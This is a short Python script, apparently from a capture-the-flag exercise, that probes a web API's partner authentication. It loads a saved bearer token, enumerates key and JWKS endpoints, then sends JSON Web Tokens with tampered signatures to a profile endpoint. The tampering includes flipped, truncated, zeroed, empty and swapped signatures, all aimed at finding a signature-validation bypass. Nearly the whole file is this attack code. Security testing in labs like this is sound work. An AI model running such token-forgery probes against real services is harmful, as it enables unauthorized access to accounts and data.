import json, urllib.request, urllib.error, time
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
ptok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
def req(path,token=None,method="GET"):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    r=urllib.request.Request(BASE+path,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
print("== key endpoints / kids ==")
paths=["/api/partner/v1/keys","/api/partner/v2/keys","/api/partner/v1/keys?kid=fm-partner-f","/api/partner/v1/keys?kid=fm-partner-g",
"/api/partner/v1/keys?kid=fm-partner-a","/api/partner/v1/keys/fm-partner-f","/api/partner/v1/key","/api/partner/v1/jwks",
"/.well-known/jwks.json","/.well-known/openid-configuration","/api/partner/v1/keys?format=jwk"]
for p in paths:
    s,b=req(p)
    print(s,p,"->",b[:100].replace("\n"," "))
    time.sleep(0.25)
print("== signature tamper tests (endpoint v2/profile) ==")
h,p,s=ptok.split(".")
import base64
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
sig=base64.urlsafe_b64decode(s+"="*(-len(s)%4))
tamp={
 "orig":ptok,
 "flip_last":h+"."+p+"."+b64u(sig[:-1]+bytes([sig[-1]^1])),
 "truncate1":h+"."+p+"."+b64u(sig[:-1]),
 "appendA":h+"."+p+"."+b64u(sig+b"\x00"),
 "zero_len":h+"."+p+".",
 "zeros":h+"."+p+"."+b64u(b"\x00"*256),
 "other_token_sig":h+"."+p+"."+open("/tmp/argus_ctf_ferrymoor/partner_token.txt").read().strip().split(".")[2],
}
for k,t in tamp.items():
    st,b=req("/api/partner/v2/profile",t)
    print(f"{k:16s} -> {st} {b[:80]}")
    time.sleep(0.25)
